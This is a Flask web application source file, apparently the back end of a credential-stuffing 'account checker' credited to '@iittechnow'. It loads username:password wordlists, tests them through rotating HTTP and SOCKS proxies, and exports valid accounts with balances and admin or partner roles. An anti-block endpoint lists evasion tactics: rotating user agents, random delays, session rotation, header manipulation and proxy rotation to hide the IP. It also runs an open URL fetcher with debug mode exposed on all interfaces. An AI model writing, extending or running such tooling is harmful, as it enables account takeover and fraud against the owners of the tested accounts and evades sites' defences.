@app.route('/api/proxy-progress/<checker_id>')
def get_proxy_progress(checker_id):
    def generate():
        while True:
            try:
                item = proxy_check_queue.get(timeout=1)
                if item['checker_id'] == checker_id:
                    yield f"data: {json.dumps(item)}\n\n"
                    if item.get('final', False) or item.get('stopped', False):
                        break
            except queue.Empty:
                if checker_id not in active_proxy_checkers:
                    break
                yield "data: {}\n\n"
    
    return Response(generate(), mimetype='text/event-stream')

@app.route('/api/get-proxy-results/<checker_id>')
def get_proxy_results(checker_id):
    if checker_id in proxy_test_results:
        results = proxy_test_results[checker_id]
        return jsonify({
            'success': True,
            'results': results
        })
    elif checker_id in active_proxy_checkers:
        proxy_checker = active_proxy_checkers[checker_id]
        return jsonify({
            'success': True,
            'results': {
                'results': proxy_checker.current_progress['results'],
                'live_proxies': proxy_checker.current_progress['live_proxies'],
                'dead_proxies': proxy_checker.current_progress['dead_proxies'],
                'stats': {
                    'total': proxy_checker.current_progress['total'],
                    'live': proxy_checker.current_progress['live'],
                    'dead': proxy_checker.current_progress['dead']
                },
                'settings': proxy_checker.current_progress['settings']
            }
        })
    else:
        return jsonify({
            'success': False,
            'message': 'Results not found'
        })

@app.route('/api/download-live-proxies/<checker_id>')
def download_live_proxies(checker_id):
    if checker_id in proxy_test_results:
        results = proxy_test_results[checker_id]
    elif checker_id in active_proxy_checkers:
        proxy_checker = active_proxy_checkers[checker_id]
        results = {
            'live_proxies': proxy_checker.current_progress['live_proxies'],
            'settings': proxy_checker.current_progress['settings']
        }
    else:
        return jsonify({
            'success': False,
            'message': 'Results not found'
        })
    
    # Create text content with live proxies
    output = io.StringIO()
    output.write(f"# Live Proxies Check Results\n")
    output.write(f"# Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
    output.write(f"# Test URL: {results.get('settings', {}).get('test_url', 'https://www.google.com')}\n")
    output.write(f"# Total Live Proxies: {len(results['live_proxies'])}\n")
    output.write(f"# Bot Count: {results.get('settings', {}).get('max_workers', 20)}\n")
    output.write(f"# Timeout: {results.get('settings', {}).get('timeout', 10)}s\n")
    output.write("=" * 80 + "\n\n")
    
    # Sort by speed (fastest first)
    live_proxies = sorted(results['live_proxies'], key=lambda x: x.get('speed', 999))
    
    for proxy in live_proxies:
        speed = proxy.get('speed', 'N/A')
        proxy_type = proxy.get('proxy_type', 'http').upper()
        ip_info = f" | IP: {proxy.get('ip_address', 'N/A')}" if proxy.get('ip_address') else ""
        output.write(f"{proxy['proxy']} # Type: {proxy_type}, Speed: {speed}s{ip_info}\n")
    
    # Create response
    output.seek(0)
    timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
    
    return Response(
        output.getvalue(),
        mimetype='text/plain',
        headers={
            'Content-Disposition': f'attachment; filename=live_proxies_{timestamp}.txt'
        }
    )

@app.route('/api/remove-dead-proxies', methods=['POST'])
def remove_dead_proxies():
    data = request.json
    checker_id = data.get('checker_id')
    
    if checker_id in proxy_test_results:
        # Create new list without dead proxies
        results = proxy_test_results[checker_id]
        live_proxies = results['live_proxies']
        
        # Create updated content
        output = io.StringIO()
        for proxy in live_proxies:
            output.write(f"{proxy['proxy']}\n")
        
        return jsonify({
            'success': True,
            'message': f'Removed {results["stats"]["dead"]} dead proxies. {results["stats"]["live"]} live proxies remaining.',
            'content': output.getvalue(),
            'live_count': len(live_proxies),
            'dead_count': results["stats"]["dead"]
        })
    else:
        return jsonify({
            'success': False,
            'message': 'Results not found'
        })

@app.route('/api/stop-checking', methods=['POST'])
def stop_checking():
    data = request.json
    checker_id = data.get('checker_id')
    
    if not checker_id or checker_id not in active_checkers:
        return jsonify({
            'success': False,
            'message': 'Checker not found or already stopped'
        })
    
    checker = active_checkers[checker_id]
    checker.stop_checking()
    
    return jsonify({
        'success': True,
        'message': 'Checker stopped successfully'
    })

@app.route('/api/progress/<checker_id>')
def get_progress(checker_id):
    def generate():
        while True:
            try:
                item = checker_queue.get(timeout=1)
                if item['checker_id'] == checker_id:
                    yield f"data: {json.dumps(item)}\n\n"
                    if item.get('final', False) or item.get('stopped', False):
                        break
            except queue.Empty:
                if checker_id not in active_checkers:
                    break
                yield "data: {}\n\n"
    
    return Response(generate(), mimetype='text/event-stream')

@app.route('/api/check-status/<checker_id>')
def check_status(checker_id):
    if checker_id in active_checkers:
        checker = active_checkers[checker_id]
        return jsonify({
            'exists': True,
            'status': checker.current_progress['status'],
            'use_proxy': checker.current_progress.get('use_proxy', True),
            'proxy_mode': checker.current_progress.get('proxy_mode', 'none'),
            'proxy_count': checker.current_progress.get('proxy_count', 0),
            'live_proxies': checker.current_progress.get('live_proxies', 0),
            'proxy_stats': checker.current_progress.get('proxy_stats', {})
        })
    else:
        return jsonify({
            'exists': False,
            'status': 'not_found'
        })
        
@app.route('/api/proxy-check-status/<checker_id>')
def proxy_check_status(checker_id):
    if checker_id in active_proxy_checkers:
        proxy_checker = active_proxy_checkers[checker_id]
        return jsonify({
            'exists': True,
            'status': proxy_checker.current_progress['status'],
            'total': proxy_checker.current_progress['total'],
            'tested': proxy_checker.current_progress['tested'],
            'live': proxy_checker.current_progress['live'],
            'dead': proxy_checker.current_progress['dead'],
            'settings': proxy_checker.current_progress['settings']
        })
    elif checker_id in proxy_test_results:
        return jsonify({
            'exists': True,
            'status': 'completed',
            'results_available': True
        })
    else:
        return jsonify({
            'exists': False,
            'status': 'not_found'
        })

@app.route('/api/upload-wordlist', methods=['POST'])
def upload_wordlist():
    if 'file' not in request.files:
        return jsonify({
            'success': False,
            'message': 'No file uploaded'
        })
    
    file = request.files['file']
    if file.filename == '':
        return jsonify({
            'success': False,
            'message': 'No file selected'
        })
    
    if file:
        filename = secure_filename(file.filename)
        file_path = os.path.join(app.config['UPLOAD_FOLDER'], filename)
        file.save(file_path)
        
        try:
            content = file.read().decode('utf-8')
        except UnicodeDecodeError:
            file.seek(0)
            try:
                content = file.read().decode('utf-8', errors='ignore')
            except:
                with open(file_path, 'rb') as f:
                    raw_data = f.read()
                    content = raw_data.decode('utf-8', errors='ignore')
        
        if not content.strip():
            with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                content = f.read()
        
        lines = content.strip().split('\n')
        valid_lines = 0
        for line in lines:
            line = line.strip()
            if line and not line.startswith('#'):
                if ':' in line:
                    parts = line.split(':', 1)
                    if len(parts) == 2 and parts[0].strip() and parts[1].strip():
                        valid_lines += 1
        
        return jsonify({
            'success': True,
            'message': 'File uploaded successfully',
            'filename': filename,
            'total_lines': len(lines),
            'valid_accounts': valid_lines,
            'content': content
        })
    
    return jsonify({
        'success': False,
        'message': 'File upload failed'
    })

@app.route('/api/upload-proxies', methods=['POST'])
def upload_proxies():
    if 'file' not in request.files:
        return jsonify({
            'success': False,
            'message': 'No file uploaded'
        })
    
    file = request.files['file']
    if file.filename == '':
        return jsonify({
            'success': False,
            'message': 'No file selected'
        })
    
    proxy_mode = request.form.get('proxy_mode', 'mixed')
    
    if file:
        filename = secure_filename(file.filename)
        file_path = os.path.join(app.config['PROXY_FOLDER'], filename)
        file.save(file_path)
        
        try:
            content = file.read().decode('utf-8')
        except UnicodeDecodeError:
            file.seek(0)
            try:
                content = file.read().decode('utf-8', errors='ignore')
            except:
                with open(file_path, 'rb') as f:
                    raw_data = f.read()
                    content = raw_data.decode('utf-8', errors='ignore')
        
        if not content.strip():
            with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                content = f.read()
        
        # Parse proxies
        proxy_manager = ProxyManager()
        
        if proxy_mode == 'mixed':
            proxy_count = proxy_manager.load_mixed_proxies(content)
        elif proxy_mode in ['http', 'https', 'socks4', 'socks5']:
            proxy_count = proxy_manager.load_from_file(content, proxy_mode)
        else:
            proxy_count = 0
        
        stats = proxy_manager.get_proxy_stats()
        
        return jsonify({
            'success': True,
            'message': f'Proxy file uploaded successfully. Found {proxy_count} proxies.',
            'filename': filename,
            'proxy_count': proxy_count,
            'proxy_mode': proxy_mode,
            'proxy_stats': stats,
            'content': content
        })
    
    return jsonify({
        'success': False,
        'message': 'File upload failed'
    })

@app.route('/api/download-results/<checker_id>')
def download_results(checker_id):
    if checker_id not in active_checkers:
        return jsonify({
            'success': False,
            'message': 'Checker not found'
        })
    
    checker = active_checkers[checker_id]
    
    output = io.StringIO()
    writer = csv.writer(output)
    
    writer.writerow(['Developer Info', 'Username', 'Password', 'Balance', 'Roles', 'Proxy', 'Proxy Type', 'Status', 'Timestamp'])
    
    for result in checker.current_progress.get('results', []):
        if result['success']:
            roles = result.get('roles', {})
            role_str = f"Partner:{roles.get('is-partner',False)} Client:{roles.get('is-client',False)} Admin:{roles.get('is-admin',False)}"
            writer.writerow([
                "Dev:- @iittechnow",
                result['username'],
                result['password'],
                result.get('balance', 'N/A'),
                role_str,
                result.get('proxy', 'No Proxy'),
                result.get('proxy_type', 'N/A').upper(),
                'VALID',
                datetime.now().strftime('%Y-%m-%d %H:%M:%S')
            ])
        else:
            writer.writerow([
                "Dev:- @iittechnow",
                result['username'],
                result['password'],
                'N/A',
                'N/A',
                'N/A',
                'N/A',
                'INVALID',
                datetime.now().strftime('%Y-%m-%d %H:%M:%S')
            ])
    
    output.seek(0)
    timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
    
    return Response(
        output.getvalue(),
        mimetype='text/csv',
        headers={
            'Content-Disposition': f'attachment; filename=results_{timestamp}.csv'
        }
    )

@app.route('/api/download-txt/<checker_id>')
def download_txt(checker_id):
    if checker_id not in active_checkers:
        return jsonify({
            'success': False,
            'message': 'Checker not found'
        })
    
    checker = active_checkers[checker_id]
    
    output = io.StringIO()
    
    output.write(f"# Account Checker Results\n")
    output.write(f"# Developer: Dev:- @iittechnow\n")
    output.write(f"# Support: https://t.me/IITTECH\n")
    output.write(f"# Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
    output.write(f"# Proxy Enabled: {checker.current_progress.get('use_proxy', False)}\n")
    output.write(f"# Proxy Mode: {checker.current_progress.get('proxy_mode', 'none')}\n")
    output.write(f"# Proxy Count: {checker.current_progress.get('proxy_count', 0)}\n")
    output.write(f"# Live Proxies: {checker.current_progress.get('live_proxies', 0)}\n")
    
    stats = checker.current_progress.get('proxy_stats', {})
    if stats.get('by_type'):
        output.write(f"# Proxy Types: ")
        type_list = []
        for proxy_type, count in stats['by_type'].items():
            type_list.append(f"{proxy_type.upper()}: {count}")
        output.write(', '.join(type_list) + "\n")
    
    output.write(f"# Total Tested: {checker.current_progress.get('tested', 0)}\n")
    output.write(f"# Valid: {checker.current_progress.get('valid', 0)}\n")
    output.write(f"# Invalid: {checker.current_progress.get('invalid', 0)}\n")
    output.write("=" * 80 + "\n\n")
    
    output.write("[ VALID ACCOUNTS ]\n")
    output.write("=" * 80 + "\n")
    for result in checker.current_progress.get('results', []):
        if result['success']:
            output.write(f"{result.get('formatted', '')}\n")
    
    output.write("\n[ INVALID ACCOUNTS ]\n")
    output.write("=" * 80 + "\n")
    for result in checker.current_progress.get('results', []):
        if not result['success']:
            output.write(f"{result['username']}:{result['password']} | Error: {result['message']}\n")
    
    output.seek(0)
    timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
    
    return Response(
        output.getvalue(),
        mimetype='text/plain',
        headers={
            'Content-Disposition': f'attachment; filename=results_{timestamp}.txt'
        }
    )

@app.route('/api/sample-wordlist')
def sample_wordlist():
    sample = """# Wordlist format: username:password (one per line)
# Example accounts:
testuser@example.com:password123
admin@test.com:admin123
user2024:Pass@2024
demo@demo.com:demo1234

# Add your credentials below:"""
    
    return jsonify({
        'success': True,
        'sample': sample
    })

@app.route('/api/sample-proxies/<proxy_type>')
def sample_proxies(proxy_type):
    samples = {
        'http': """# HTTP Proxies format: ip:port (one per line)
# Example HTTP proxies:
123.45.67.89:8080
98.76.54.32:3128
proxy.example.com:8080
192.168.1.100:8888

# Add your HTTP proxies below:""",
        
        'socks4': """# SOCKS4 Proxies format: ip:port (one per line)
# Example SOCKS4 proxies:
111.222.333.444:1080
55.66.77.88:4145
socks4.proxy.com:1080
192.168.1.101:1080

# Add your SOCKS4 proxies below:""",
        
        'socks5': """# SOCKS5 Proxies format: ip:port (one per line)
# Example SOCKS5 proxies:
222.333.444.555:1080
99.88.77.66:1080
socks5.proxy.com:1080
192.168.1.102:1080

# Add your SOCKS5 proxies below:""",
        
        'mixed': """# Mixed Proxies format: protocol://ip:port (one per line)
# Example mixed proxies:
http://123.45.67.89:8080
https://secure.proxy.com:3128
socks4://111.222.333.444:1080
socks5://222.333.444.555:1080
192.168.1.100:8080  # Will be treated as HTTP

# Add your mixed proxies below:"""
    }
    
    sample = samples.get(proxy_type, samples['mixed'])
    
    return jsonify({
        'success': True,
        'proxy_type': proxy_type,
        'sample': sample
    })

@app.route('/api/get-proxy-sources/<proxy_type>')
def get_proxy_sources(proxy_type):
    sources = {
        'http': {
            'free_sources': [
                'https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all',
                'https://www.proxy-list.download/api/v1/get?type=http',
                'https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt',
                'https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt'
            ],
            'description': 'HTTP proxies work for most websites and are the most common type.'
        },
        'socks4': {
            'free_sources': [
                'https://api.proxyscrape.com/v2/?request=getproxies&protocol=socks4&timeout=10000&country=all&ssl=all&anonymity=all',
                'https://www.proxy-list.download/api/v1/get?type=socks4',
                'https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt',
                'https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks4.txt'
            ],
            'description': 'SOCKS4 proxies are faster than HTTP but less secure than SOCKS5.'
        },
        'socks5': {
            'free_sources': [
                'https://api.proxyscrape.com/v2/?request=getproxies&protocol=socks5&timeout=10000&country=all&ssl=all&anonymity=all',
                'https://www.proxy-list.download/api/v1/get?type=socks5',
                'https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt',
                'https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks5.txt'
            ],
            'description': 'SOCKS5 proxies are the most secure and support UDP, but may be slower.'
        }
    }
    
    if proxy_type in sources:
        return jsonify({
            'success': True,
            'proxy_type': proxy_type,
            'sources': sources[proxy_type]
        })
    else:
        return jsonify({
            'success': False,
            'message': 'Invalid proxy type'
        })

@app.route('/api/test-custom-url', methods=['POST'])
def test_custom_url():
    data = request.json
    test_url = data.get('test_url', '').strip()
    timeout = data.get('timeout', 10)
    
    if not test_url:
        return jsonify({
            'success': False,
            'message': 'Test URL is required'
        })
    
    if not test_url.startswith(('http://', 'https://')):
        return jsonify({
            'success': False,
            'message': 'URL must start with http:// or https://'
        })
    
    try:
        response = requests.get(test_url, timeout=timeout)
        
        return jsonify({
            'success': True,
            'message': f'URL test successful. Status: {response.status_code}',
            'status_code': response.status_code,
            'content_length': len(response.content),
            'headers': dict(response.headers),
            'sample_content': response.text[:500]
        })
    except requests.exceptions.Timeout:
        return jsonify({
            'success': False,
            'message': 'URL test timeout'
        })
    except requests.exceptions.ConnectionError:
        return jsonify({
            'success': False,
            'message': 'URL connection failed'
        })
    except Exception as e:
        return jsonify({
            'success': False,
            'message': f'URL test error: {str(e)}'
        })

@app.route('/api/clear-checker/<checker_id>', methods=['POST'])
def clear_checker(checker_id):
    if checker_id in active_checkers:
        del active_checkers[checker_id]
    
    if checker_id in active_proxy_checkers:
        del active_proxy_checkers[checker_id]
    
    if checker_id in proxy_test_results:
        del proxy_test_results[checker_id]
    
    return jsonify({
        'success': True,
        'message': 'Checker cleared'
    })

@app.route('/api/get-anti-block-tips')
def get_anti_block_tips():
    tips = {
        'tips': [
            'Using rotating user agents to avoid fingerprinting',
            'Random delays between requests (3-8 seconds)',
            'Session rotation every 3 accounts',
            'Advanced header manipulation',
            'Human-like request patterns',
            'Automatic retry on rate limits',
            'Proxy rotation to hide IP address',
            'Mix of different proxy types for better anonymity',
            'SOCKS5 proxies for better security and UDP support',
            'HTTP proxies for general purpose use',
            'SOCKS4 proxies for speed when security is not critical',
            'Always check proxies before using them',
            'Remove dead proxies to improve speed',
            'Use custom bot count based on your system capability',
            'Test proxies on target website for better accuracy',
            'Use content checking to verify specific responses'
        ],
        'recommended_settings': {
            'min_delay': 3,
            'max_delay': 8,
            'session_rotate': 3,
            'max_retries': 3,
            'proxy_rotation': 'Every session',
            'proxy_mixing': 'Use mixed proxies for maximum anonymity',
            'proxy_check_bots': '20-50 for optimal performance',
            'proxy_timeout': '10 seconds',
            'test_url': 'Target website or https://www.google.com'
        }
    }
    return jsonify(tips)

if __name__ == '__main__':
    app.run(debug=True, host='0.0.0.0', port=5000)